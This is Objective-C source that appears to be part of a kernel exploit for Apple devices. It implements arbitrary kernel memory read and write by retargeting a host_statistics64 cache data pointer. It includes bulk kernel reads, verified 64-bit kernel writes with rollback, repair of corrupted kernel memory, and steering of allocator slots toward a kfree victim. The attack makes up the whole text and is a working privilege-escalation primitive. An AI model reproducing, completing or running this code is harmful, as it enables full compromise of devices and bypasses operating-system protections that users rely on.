                          @"+0x%03zx ->", (size_t)kSmearSlotSteerQwords[steer]]];
        NSError *steerError = nil;
        BOOL steerOK = [self write64ExactAtAddress:
                base + kSmearSlotSteerQwords[steer]
                         value:steerValue error:&steerError];
        [self emit:[NSString stringWithFormat:@"KRW SMEAR SLOT-STEER "
                          @"+0x%03zx %@ (val %@)",
                   (size_t)kSmearSlotSteerQwords[steer],
                   steerOK ? @"ok" : @"failed",
                   KRWHex64(steerValue)]];
        (void)steerError;
    }
    sKRWSmearProgressTag = tag;
    NSUInteger nonzero = 0;
    NSUInteger logged = 0;
    NSUInteger changes = 0;
    NSUInteger failed = 0;
    for (size_t probe = 0; probe < probeCount; ++probe) {
        const uint64_t offset = kSmearProbeWindows[probe];
        const uint64_t address = base + offset;
        uint64_t words[2] = {0, 0};
        NSError *error = nil;
        if (![self bulkReadAtAddress:address output:words size:sizeof(words)
                              error:&error]) {
            ++failed;
            [self emit:[NSString stringWithFormat:@"KRW SMEAR %@ +0x%03x "
                              @"failed %@", tag, offset,
                              error.localizedDescription ?: @"unknown"]];
            continue;
        }
        for (size_t half = 0; half < 2; ++half) {
            const uint64_t qwordOffset = offset + half * sizeof(uint64_t);
            const uint64_t value = words[half];
            if (value != 0) {
                ++nonzero;
                if (logged < kSmearLogCap) {
                    [self emit:[NSString stringWithFormat:
                        @"KRW SMEAR %@ +0x%03zx=%016llx", tag, qwordOffset,
                        (unsigned long long)value]];
                    ++logged;
                }
            }
            uint64_t expected = 0;
            for (size_t entry = 0;
                 entry < sizeof(kSmearBaseline) / sizeof(kSmearBaseline[0]);
                 ++entry) {
                const KRWSmearBaselineEntry *baseline = &kSmearBaseline[entry];
                if (baseline->offset != qwordOffset) continue;
                expected = baseline->slideRelative
                    ? (uint64_t)(base + baseline->value)
                    : (uint64_t)baseline->value;
                break;
            }
            if (value == expected) continue;
            ++changes;
            if (changes <= kSmearLogCap) {
                [self emit:[NSString stringWithFormat:
                    @"KRW SMEAR DIFF +0x%03zx %016llx -> %016llx (base "
                    @"%016llx)", qwordOffset,
                    (unsigned long long)expected, (unsigned long long)value,
                    (unsigned long long)base]];
            }
        }
        // beta56: write this window's two qwords straight back to the
        // baseline -- one write per probe, never a storm. A write that
        // fails is logged and does not stop the loop. beta58: the slot
        // qwords (0x1e0/e8/f0) are steered to base+0x1000 instead of the
        // baseline -- the bomb's kfree victim in the next panic is the
        // answer (see kSmearSlotSteerQwords).
        for (size_t half = 0; half < 2; ++half) {
            const uint64_t qwordOffset = offset + half * sizeof(uint64_t);
            uint64_t expected = 0;
            BOOL steered = NO;
            for (size_t steer = 0;
                 steer < sizeof(kSmearSlotSteerQwords) /
                         sizeof(kSmearSlotSteerQwords[0]);
                 ++steer) {
                if (kSmearSlotSteerQwords[steer] != qwordOffset) continue;
                expected = base + (uint64_t)kSmearSlotSteerOffset;
                steered = YES;
                break;
            }
            if (!steered) {
                for (size_t entry = 0;
                     entry < sizeof(kSmearBaseline) /
                             sizeof(kSmearBaseline[0]);
                     ++entry) {
                    const KRWSmearBaselineEntry *baseline =
                        &kSmearBaseline[entry];
                    if (baseline->offset != qwordOffset) continue;
                    expected = baseline->slideRelative
                        ? (uint64_t)(base + baseline->value)
                        : (uint64_t)baseline->value;
                    break;
                }
            }
            NSError *writeError = nil;
            if ([self write64ExactAtAddress:address + half * sizeof(uint64_t)
                                     value:expected error:&writeError]) {
                [self emit:[NSString stringWithFormat:@"KRW SMEAR REPAIR "
                                  @"+0x%03zx ok", qwordOffset]];
            } else {
                [self emit:[NSString stringWithFormat:@"KRW SMEAR REPAIR "
                                  @"+0x%03zx failed %@", qwordOffset,
                                  writeError.localizedDescription ?: @"unknown"]];
            }
        }
    }
    [self emit:[NSString stringWithFormat:@"KRW SMEAR %@ done nonzero=%lu "
                      @"changes=%lu failed=%lu", tag,
               (unsigned long)nonzero, (unsigned long)changes,
               (unsigned long)failed]];
    sKRWSmearProgressTag = nil;
}

// beta52: write the whole at-rest baseline back into the window through
// the exact path (synchronous stores -- the ack redirect and the gap
// restore both prove it carries no late mapped store). Returns the number
// of qwords written; failures log and do not stop the loop (a rejected
// write is itself data).
- (NSUInteger)smearRepairBaselineWithTag:(NSString *)tag {
    const uint64_t base = kSmearWindowLinkStart + self.slide;
    const size_t entryCount =
        sizeof(kSmearBaseline) / sizeof(kSmearBaseline[0]);
    NSUInteger wrote = 0;
    for (size_t entry = 0; entry < entryCount; ++entry) {
        const KRWSmearBaselineEntry *baseline = &kSmearBaseline[entry];
        const uint64_t address = base + baseline->offset;
        const uint64_t value = baseline->slideRelative
            ? (uint64_t)(base + baseline->value)
            : (uint64_t)baseline->value;
        NSError *error = nil;
        if ([self write64ExactAtAddress:address value:value error:&error]) {
            ++wrote;
            // beta55: per-write line -- beta52/53/54 died REPAIR+9 s with
            // no summary line; the per-write log names the exact write the
            // session dies at (if it is a write and not the phase end).
            [self emit:[NSString stringWithFormat:@"KRW SMEAR REPAIR "
                              @"+0x%03x ok", baseline->offset]];
        } else {
            [self emit:[NSString stringWithFormat:
                @"KRW SMEAR REPAIR +0x%03zx failed %@", baseline->offset,
                error.localizedDescription ?: @"unknown"]];
        }
    }
    [self emit:[NSString stringWithFormat:@"KRW SMEAR REPAIR %@ wrote=%lu/%lu",
        tag, (unsigned long)wrote, (unsigned long)entryCount]];
    return wrote;
}

- (BOOL)bulkReadAtAddress:(uint64_t)address
                   output:(void *)output
                     size:(size_t)size
                    error:(NSError **)error {
    if (!_bulk.active) {
        return [self fail:@"bulk read requested without an open session"
                         code:85 error:error];
    }
    if (size == 0) return YES;
    if (!output || !KRWIsCanonicalKernelAddress(address)) {
        return [self fail:@"bulk read received an invalid kernel range"
                         code:85 error:error];
    }
    uint64_t requestedEnd = 0;
    if (__builtin_add_overflow(address, (uint64_t)size - 1,
                               &requestedEnd) ||
        !KRWIsCanonicalKernelAddress(requestedEnd)) {
        return [self fail:@"bulk read kernel range overflow"
                         code:85 error:error];
    }
    if (BulkElapsedMilliseconds(_bulk.startTicks) >
        kBulkSessionLimitMilliseconds) {
        return [self fail:@"bulk session exceeded its 30 minute bound"
                         code:85 error:error];
    }

    uint8_t *destination = output;
    uint64_t cursor = address;
    size_t remaining = size;
    const uint64_t pageMask = kBulkPageSize - 1;
    const size_t windowSize =
        (size_t)_target.bulkReadCount * sizeof(uint32_t);
    while (remaining != 0) {
        if (_bulk.windowCount >= kBulkWindowLimit) {
            return [self fail:@"bulk session window limit reached"
                             code:85 error:error];
        }
        uint64_t pageOffset = cursor & pageMask;
        size_t pageRemaining = (size_t)(kBulkPageSize - pageOffset);
        size_t amount = MIN(remaining, pageRemaining);
        amount = MIN(amount, windowSize);

        // The 16-byte flavor-3 record matches one allocator tag granule.
        // Align every copyout so the kernel memcpy cannot cross into a
        // differently tagged neighboring allocation.
        uint64_t windowStart = cursor & ~((uint64_t)windowSize - 1);
        size_t sourceOffset = (size_t)(cursor - windowStart);
        amount = MIN(amount, windowSize - sourceOffset);
        if (_bulk.currentData != windowStart &&
            ![self setBulkReadDataPointer:windowStart forceExact:NO
                                    error:error]) {
            return NO;
        }
        // Runs every window, including unchanged-pointer iterations: a late
        // store from the previous retarget can corrupt the field between
        // windows.
        if (![self confirmBulkReadPointerForCopyout:error]) {
            return NO;
        }

        uint32_t words[CYANIDE_HOST_VM_INFO64_COUNT] = {0};
        mach_msg_type_number_t hostCount = 0;
        kern_return_t hostReturn = BulkHostStatisticsFill(
            _target.bulkReadFlavor, _target.bulkReadCount, 1,
            words, &hostCount);
        if (hostReturn != KERN_SUCCESS ||
            hostCount != _target.bulkReadCount) {
            return [self fail:[NSString stringWithFormat:
                @"bulk copyout %@ failed kr=0x%x count=%u",
                KRWHex64(windowStart), hostReturn, hostCount]
                             code:85 error:error];
        }
        memcpy(destination, (const uint8_t *)words + sourceOffset, amount);
        ++_bulk.windowCount;
        if (sKRWSmearProgressTag &&
            _bulk.windowCount % kSmearProgressStride == 0) {
            [self emit:[NSString stringWithFormat:
                @"KRW SMEAR %@ progress %lu windows", sKRWSmearProgressTag,
                (unsigned long)_bulk.windowCount]];
        }
        destination += amount;
        cursor += amount;
        remaining -= amount;
    }

    // Gap restore: the late 16-byte carrier store smears +0x18 with a zone
    // pointer at some point after a retarget load, and the frozen entry makes
    // every third-party host_statistics64(3,>=4) copy from it. Putting the
    // safe static originalData back after each read leaves the between-reads
    // gap holding a valid pointer (third parties copy harmless garbage
    // instead of faulting); the next read's retarget overwrites it again.
    // The exact path's store is synchronous (the ack redirect uses it), so
    // the restore carries no late store of its own. Observed-write baseline
    // reads skip it: their range check needs currentData untouched.
    if (!_bulk.skipGapRestore && _bulk.currentData != _bulk.originalData) {
        NSError *restoreError = nil;
        if ([self write64ExactAtAddress:_bulk.control + 0x18
                                  value:_bulk.originalData
                                  error:&restoreError]) {
            _bulk.currentData = _bulk.originalData;
        }
    }
    return YES;
}

#if !KRW_SETUP_ONLY

- (BOOL)waitForBulkReadValue:(uint64_t)value
                   atAddress:(uint64_t)address
                       error:(NSError **)error {
    if (!_bulk.active || !_bulk.ackReady) {
        return [self fail:@"observed write requires an acknowledged bulk session"
                         code:87 error:error];
    }
    const size_t windowSize =
        (size_t)_target.bulkReadCount * sizeof(uint32_t);
    uint64_t addressEnd = 0;
    uint64_t windowEnd = 0;
    if (__builtin_add_overflow(address, sizeof(uint64_t), &addressEnd) ||
        __builtin_add_overflow(_bulk.currentData, windowSize, &windowEnd) ||
        address < _bulk.currentData || addressEnd > windowEnd) {
        return [self fail:@"observed target is outside the current cache window"
                         code:87 error:error];
    }

    const size_t sourceOffset = (size_t)(address - _bulk.currentData);
    uint64_t start = mach_absolute_time();
    uint64_t observed = 0;
    while (BulkElapsedMilliseconds(start) <= 1500) {
        if (_bulk.valuePollCount >= kBulkPollLimit) {
            return [self fail:@"observed write poll limit reached"
                             code:87 error:error];
        }
        uint32_t words[CYANIDE_HOST_VM_INFO64_COUNT] = {0};
        mach_msg_type_number_t hostCount = 0;
        kern_return_t hostReturn = BulkHostStatisticsFill(
            _target.bulkReadFlavor, _target.bulkReadCount, 1,
            words, &hostCount);
        ++_bulk.valuePollCount;
        if (hostReturn != KERN_SUCCESS ||
            hostCount != _target.bulkReadCount) {
            return [self fail:[NSString stringWithFormat:
                @"observed write copy failed kr=0x%x count=%u",
                hostReturn, hostCount] code:87 error:error];
        }
        memcpy(&observed, (const uint8_t *)words + sourceOffset,
               sizeof(observed));
        if (observed == value) return YES;
        usleep(1000);
    }
    return [self fail:[NSString stringWithFormat:
        @"observed write timed out address=%@ wanted=%@ observed=%@",
        KRWHex64(address), KRWHex64(value), KRWHex64(observed)] code:87 error:error];
}

- (BOOL)observedWrite64AtAddress:(uint64_t)address
                           value:(uint64_t)value
                           error:(NSError **)error {
    if (!_bulk.active || !_bulk.ackReady) {
        return [self fail:@"observed write requires an acknowledged bulk session"
                         code:87 error:error];
    }
    uint64_t addressEnd = 0;
    if ((address & 7) != 0 || !KRWIsCanonicalKernelAddress(address) ||
        __builtin_add_overflow(address, sizeof(uint64_t), &addressEnd) ||
        !KRWIsCanonicalKernelAddress(addressEnd - 1)) {
        return [self fail:@"observed write requires a canonical aligned 8-byte word"
                         code:87 error:error];
    }

    const size_t primaryWindow =
        (size_t)_target.bulkReadCount * sizeof(uint32_t);
    const size_t ackWindow =
        (size_t)_target.bulkReadAckCount * sizeof(uint32_t);
    const struct {
        uint64_t start;
        size_t size;
    } protectedRanges[] = {
        {_bulk.control, 0x28},
        {_bulk.ackControl, 0x28},
        {_bulk.originalData, primaryWindow},
        {_bulk.ackOriginalData, ackWindow},
    };
    for (NSUInteger i = 0;
         i < sizeof(protectedRanges) / sizeof(protectedRanges[0]); ++i) {
        uint64_t protectedEnd = 0;
        if (protectedRanges[i].start != 0 &&
            !__builtin_add_overflow(protectedRanges[i].start,
                                    protectedRanges[i].size,
                                    &protectedEnd) &&
            address < protectedEnd && addressEnd > protectedRanges[i].start) {
            return [self fail:@"observed target overlaps bulk-session state"
                             code:87 error:error];
        }
    }

    uint64_t baseline = 0;
    _bulk.skipGapRestore = YES;
    BOOL baselineRead = [self bulkReadAtAddress:address output:&baseline
                                           size:sizeof(baseline) error:error];
    _bulk.skipGapRestore = NO;
    if (!baselineRead) {
        return NO;
    }
    if (baseline == value) return YES;

    NSError *writeError = nil;
    KRWModelLoadResult *zeroResult = nil;
    KRWModelLoadResult *maxResult = nil;
    BOOL issued = NO;
    const BOOL h12DirectZero = _target.hwxCPUSubtype == 3 &&
        _target.zeroMapCount == 1 && value == 0;
    if (h12DirectZero) {
        // H12's native zero carrier can publish parser residue after the
        // zero store. Its sealed direct writer has a dedicated exact-zero
        // route, so retain that route for a requested final zero.
        issued = [self write64ExactAtAddress:address value:value
                                  error:&writeError];
    } else if (value == UINT64_MAX) {
        issued = [self write64MaxAtAddress:address value:value
                                 loadResult:&maxResult error:&writeError];
    } else if (KRWNeedsH12CleanZero(&_target, value)) {
        issued = [self write64ExactAtAddress:address value:0
                                       error:&writeError] &&
            [self write64MaxAtAddress:address value:value
                           loadResult:&maxResult error:&writeError];
    } else if (BulkUsesComposedExactWrite(&_target)) {
        issued = [self composedWrite64AtAddress:address value:value
                                  zeroLoadResult:&zeroResult
                                   maxLoadResult:&maxResult
                                           error:&writeError];
    } else {
        issued = [self write64ExactAtAddress:address value:value
                                  error:&writeError];
    }
    BOOL verified = issued &&
        [self waitForBulkReadValue:value atAddress:address
                            error:&writeError];
    if (verified) {
        [self releaseObservedLoadResult:zeroResult];
        [self releaseObservedLoadResult:maxResult];
        return YES;
    }

    // A rejected or early-returning carrier can still publish a store. Put
    // the exact value observed on entry back and prove the rollback.
    NSError *rollbackError = nil;
    KRWModelLoadResult *rollbackZero = nil;
    KRWModelLoadResult *rollbackMax = nil;
    BOOL rollbackIssued = NO;
    const BOOL h12RollbackZero = _target.hwxCPUSubtype == 3 &&
        _target.zeroMapCount == 1 && baseline == 0;
    if (h12RollbackZero) {
        rollbackIssued = [self write64ExactAtAddress:address value:baseline
                                          error:&rollbackError];
    } else if (baseline == UINT64_MAX) {
        rollbackIssued = [self write64MaxAtAddress:address value:baseline
                                         loadResult:&rollbackMax
                                              error:&rollbackError];
    } else if (KRWNeedsH12CleanZero(&_target, baseline)) {
        rollbackIssued = [self write64ExactAtAddress:address value:0
                                               error:&rollbackError] &&
            [self write64MaxAtAddress:address value:baseline
                           loadResult:&rollbackMax error:&rollbackError];
    } else if (BulkUsesComposedExactWrite(&_target)) {
        rollbackIssued = [self composedWrite64AtAddress:address
                                                   value:baseline
                                          zeroLoadResult:&rollbackZero
                                           maxLoadResult:&rollbackMax
                                                   error:&rollbackError];
    } else {
        rollbackIssued = [self write64ExactAtAddress:address value:baseline
                                          error:&rollbackError];
    }
    BOOL rollbackVerified = rollbackIssued &&
        [self waitForBulkReadValue:baseline atAddress:address
                            error:&rollbackError];
    if (rollbackVerified) {
        [self releaseObservedLoadResult:rollbackZero];
        [self releaseObservedLoadResult:rollbackMax];
    }
    return [self fail:[NSString stringWithFormat:
        @"observed write failed: %@; rollback=%@%@",
        writeError.localizedDescription ?: @"carrier or verification failure",
        rollbackVerified ? @"succeeded" : @"failed",
        rollbackError ? [NSString stringWithFormat:@" (%@)",
            rollbackError.localizedDescription] : @""]
                     code:87 error:error];
}

- (BOOL)observedWriteBufferAtAddress:(uint64_t)address
                               input:(const void *)input
                                size:(size_t)size
                               error:(NSError **)error {
    if (size == 0) return YES;
    if (!_bulk.active || !_bulk.ackReady) {
        return [self fail:@"observed buffer write requires an acknowledged session"
                         code:89 error:error];
    }
    uint64_t last = 0;
    if (!input || size > kObservedWriteBufferLimit ||
        !KRWIsCanonicalKernelAddress(address) ||
        __builtin_add_overflow(address, (uint64_t)size - 1, &last) ||
        !KRWIsCanonicalKernelAddress(last)) {
        return [self fail:@"observed buffer write has an invalid range"
                         code:89 error:error];
    }

    uint64_t shadowStart = address & ~7ULL;
    uint64_t shadowLast = last & ~7ULL;
    uint64_t wordCount64 = ((shadowLast - shadowStart) >> 3) + 1;
    if (wordCount64 > NSUIntegerMax / sizeof(uint64_t)) {
        return [self fail:@"observed buffer write shadow is too large"
                         code:89 error:error];
    }
    NSUInteger wordCount = (NSUInteger)wordCount64;
    NSUInteger shadowLength = wordCount * sizeof(uint64_t);
    if (wordCount > kBulkWindowLimit - _bulk.windowCount) {
        return [self fail:@"observed buffer snapshot exceeds session budget"
                         code:89 error:error];
    }

    NSMutableData *original = [NSMutableData dataWithLength:shadowLength];
    NSMutableData *desired = [NSMutableData dataWithLength:shadowLength];
    if (![self bulkReadAtAddress:shadowStart output:original.mutableBytes
                            size:shadowLength error:error]) {
        return NO;
    }
    [desired setData:original];
    NSUInteger payloadOffset = (NSUInteger)(address - shadowStart);
    memcpy((uint8_t *)desired.mutableBytes + payloadOffset, input, size);

    const uint64_t *originalWords = original.bytes;
    const uint64_t *desiredWords = desired.bytes;
    NSUInteger changedCount = 0;
    for (NSUInteger index = 0; index < wordCount; ++index) {
        if (originalWords[index] != desiredWords[index]) ++changedCount;
    }
    NSUInteger reserve = 0;
    if (__builtin_mul_overflow(changedCount, (NSUInteger)2, &reserve) ||
        __builtin_add_overflow(reserve, wordCount, &reserve) ||
        __builtin_add_overflow(reserve, wordCount, &reserve) ||
        reserve > kBulkWindowLimit - _bulk.windowCount) {
        return [self fail:@"observed buffer verification exceeds session budget"
                         code:89 error:error];
    }

    NSMutableIndexSet *attempted = [NSMutableIndexSet indexSet];
    NSError *operationError = nil;
    BOOL operationOK = YES;
    for (NSUInteger index = 0; index < wordCount; ++index) {
        if (originalWords[index] == desiredWords[index]) continue;
        [attempted addIndex:index];
        uint64_t wordAddress = shadowStart + index * sizeof(uint64_t);
        if (![self observedWrite64AtAddress:wordAddress
                                      value:desiredWords[index]
                                      error:&operationError]) {
            operationOK = NO;
            break;
        }
    }

    NSMutableData *verification = nil;
    if (operationOK) {
        verification = [NSMutableData dataWithLength:shadowLength];
        operationOK = [self bulkReadAtAddress:shadowStart
                                       output:verification.mutableBytes
                                         size:shadowLength
                                        error:&operationError] &&
            [verification isEqualToData:desired];
        if (!operationOK && !operationError) {
            operationError = [NSError errorWithDomain:KRWBulkErrorDomain code:89
                userInfo:@{NSLocalizedDescriptionKey:
                    @"observed buffer verification mismatch"}];
        }
    }

    if (!operationOK) {
        NSError *rollbackError = nil;
        BOOL rolledBack = YES;
        NSUInteger index = attempted.lastIndex;
        while (index != NSNotFound) {
            uint64_t wordAddress = shadowStart + index * sizeof(uint64_t);
            NSError *oneError = nil;
            if (![self observedWrite64AtAddress:wordAddress
                                          value:originalWords[index]
                                          error:&oneError]) {
                rolledBack = NO;
                if (!rollbackError) rollbackError = oneError;
            }
            index = [attempted indexLessThanIndex:index];
        }
        NSMutableData *rolledBackBytes =
            [NSMutableData dataWithLength:shadowLength];
        BOOL rollbackRead = [self bulkReadAtAddress:shadowStart
                                             output:rolledBackBytes.mutableBytes
                                               size:shadowLength
                                              error:&rollbackError];
        rolledBack = rolledBack && rollbackRead &&
            [rolledBackBytes isEqualToData:original];
        return [self fail:[NSString stringWithFormat:
            @"observed buffer write failed (%@); rollback=%@%@",
            operationError.localizedDescription ?: @"unknown",
            rolledBack ? @"succeeded" : @"failed",
            rollbackError ? [NSString stringWithFormat:@" (%@)",
                rollbackError.localizedDescription] : @""]
                         code:89 error:error];
    }

    return YES;
}

#endif

#pragma mark - Bulk session teardown

- (BOOL)endBulkReadSessionWithError:(NSError **)error {
    if (!_bulk.active) return YES;
    [self stopKeepAlivePing];
    [self stopWatchdog];

    if (!_bulk.ackReady) {
        // A begin that failed before the acknowledgement cache was ready
        // leaves the session half configured, and the ordered restore path
        // below cannot run without an acknowledged session.  Restore the
        // primary data pointer directly and drop the session so every later
        // read falls back to the sealed path instead of failing forever.
        NSError *directError = nil;
        BOOL directRestore = NO;
        if (BulkUsesComposedExactWrite(&_target) && _target.zeroMapCount == 1) {
            directRestore = [self composedWrite64AtAddress:
                _bulk.control + 0x18
                                                   value:_bulk.originalData
                                                   error:&directError];
        } else {
            directRestore = [self write64MaxAtAddress:
                _bulk.control + 0x18
                                               value:_bulk.originalData
                                               error:&directError];
        }
        _bulk.active = NO;
        _bulk.ackReady = NO;
        _bulk.pointerUncertain = NO;
        _bulk.ackPointerUncertain = NO;
        [self selectRuntimePrimitives];
        if (!directRestore) {
            return [self fail:[NSString stringWithFormat:
                @"bulk partial-session restore failed: %@",
                directError.localizedDescription ?: @"unknown"]
                         code:86 error:error];
        }
        return YES;
    }

    BOOL result = [self performBulkReadSessionTeardownWithError:error];
    if (!result) {
        // Even when an ordered restore step failed, stop routing reads
        // through the half torn down cache.
        _bulk.active = NO;
        _bulk.ackReady = NO;
    }
    [self selectRuntimePrimitives];
    return result;
}

- (BOOL)performBulkReadSessionTeardownWithError:(NSError **)error {
    if (!_bulk.active) return YES;

    NSError *restoreError = nil;
    BOOL restored = [self setBulkReadDataPointer:_bulk.originalData
                                      forceExact:_bulk.pointerUncertain
                                           error:&restoreError];
    if (!restored) {
        return [self fail:[NSString stringWithFormat:
            @"bulk data-pointer restore failed: %@",
            restoreError.localizedDescription ?: @"unknown"]
                         code:86 error:error];
    }

    BOOL ackRestored = YES;
    KRWModelLoadResult *ackRestoreZero = nil;
    KRWModelLoadResult *ackRestoreMax = nil;
    if (_bulk.ackPointerUncertain ||
        _bulk.ackCurrentData != _bulk.ackOriginalData) {
        const BOOL monotonic = !_bulk.ackPointerUncertain &&
            _bulk.ackOriginalData > _bulk.ackCurrentData;
        _bulk.ackPointerUncertain = YES;
        if (monotonic) {
            ackRestored = [self write64MaxAtAddress:
                _bulk.ackControl + 0x18
                                                value:_bulk.ackOriginalData
                                           loadResult:&ackRestoreMax
                                                error:&restoreError];
            if (ackRestored && _target.zeroMapCount == 2) {
                // This cache cannot acknowledge its own pointer. Only H18's
                // asynchronous carrier needs the measured visibility bound.
                usleep(1200 * 1000);
            }
        } else if (BulkUsesComposedExactWrite(&_target) &&
                   _target.zeroMapCount == 1) {
            ackRestored = [self composedWrite64AtAddress:
                _bulk.ackControl + 0x18
                                                   value:_bulk.ackOriginalData
                                          zeroLoadResult:&ackRestoreZero
                                           maxLoadResult:&ackRestoreMax
                                                   error:&restoreError];
        } else {
            ackRestored = [self write64ExactAtAddress:_bulk.ackControl + 0x18
                                           value:_bulk.ackOriginalData
                                           error:&restoreError];
        }
        if (ackRestored) {
            _bulk.ackCurrentData = _bulk.ackOriginalData;
            _bulk.ackPointerUncertain = NO;
            [self releaseObservedLoadResult:ackRestoreZero];
            [self releaseObservedLoadResult:ackRestoreMax];
        }
    }
    if (!ackRestored) {
        return [self fail:[NSString stringWithFormat:
            @"bulk acknowledgement-pointer restore failed: %@",
            restoreError.localizedDescription ?: @"unknown"]
                         code:86 error:error];
    }

    kern_return_t hostReturn = KERN_FAILURE;
    mach_msg_type_number_t hostCount = 0;
    KRWModelLoadResult *ackCurrentResult = nil;
    KRWModelLoadResult *ackLastResult = nil;
    NSError *ackCurrentError = nil;
    NSError *ackLastError = nil;
    BOOL resetAckCurrent = [self zero64AtAddress:_bulk.ackControl + 8
                                      loadResult:&ackCurrentResult
                                           error:&ackCurrentError];
    BOOL resetAckLast = resetAckCurrent &&
        [self zero64AtAddress:_bulk.ackControl
                   loadResult:&ackLastResult error:&ackLastError];
    if (!resetAckLast) {
        NSError *cause = ackCurrentError ?: ackLastError;
        return [self fail:[NSString stringWithFormat:
            @"bulk acknowledgement-cache rearm failed: %@",
            cause.localizedDescription ?: @"unknown"]
                         code:86 error:error];
    }
    NSData *ackRearmed = BulkHostStatisticsCacheCopy(
        _target.bulkReadAckFlavor, _target.bulkReadAckCount, 1,
        &hostReturn, &hostCount);
    if (!ackRearmed ||
        ackRearmed.length !=
            (size_t)_target.bulkReadAckCount * sizeof(uint32_t)) {
        return [self fail:[NSString stringWithFormat:
            @"bulk acknowledgement-cache refresh failed kr=0x%x count=%u",
            hostReturn, hostCount] code:86 error:error];
    }
    [self releaseObservedLoadResult:ackCurrentResult];
    [self releaseObservedLoadResult:ackLastResult];

    KRWModelLoadResult *currentResult = nil;
    KRWModelLoadResult *lastResult = nil;
    NSError *currentError = nil;
    NSError *lastError = nil;
    BOOL resetCurrent = [self zero64AtAddress:_bulk.control + 8
                                   loadResult:&currentResult
                                        error:&currentError];
    BOOL resetLast = resetCurrent &&
        [self zero64AtAddress:_bulk.control
                   loadResult:&lastResult error:&lastError];
    if (!resetLast) {
        NSError *cause = currentError ?: lastError;
        return [self fail:[NSString stringWithFormat:
            @"bulk primary-cache rearm failed: %@",
            cause.localizedDescription ?: @"unknown"]
                         code:86 error:error];
    }
    NSData *rearmed = BulkHostStatisticsCacheCopy(
        _target.bulkReadFlavor, _target.bulkReadCount, 1,
        &hostReturn, &hostCount);
    size_t windowSize =
        (size_t)_target.bulkReadCount * sizeof(uint32_t);
    if (!rearmed || rearmed.length != windowSize) {
        return [self fail:[NSString stringWithFormat:
            @"bulk primary-cache refresh failed kr=0x%x count=%u",
            hostReturn, hostCount] code:86 error:error];
    }
    [self releaseObservedLoadResult:currentResult];
    [self releaseObservedLoadResult:lastResult];

    memset(&_bulk, 0, sizeof(_bulk));
    return YES;
}

@end
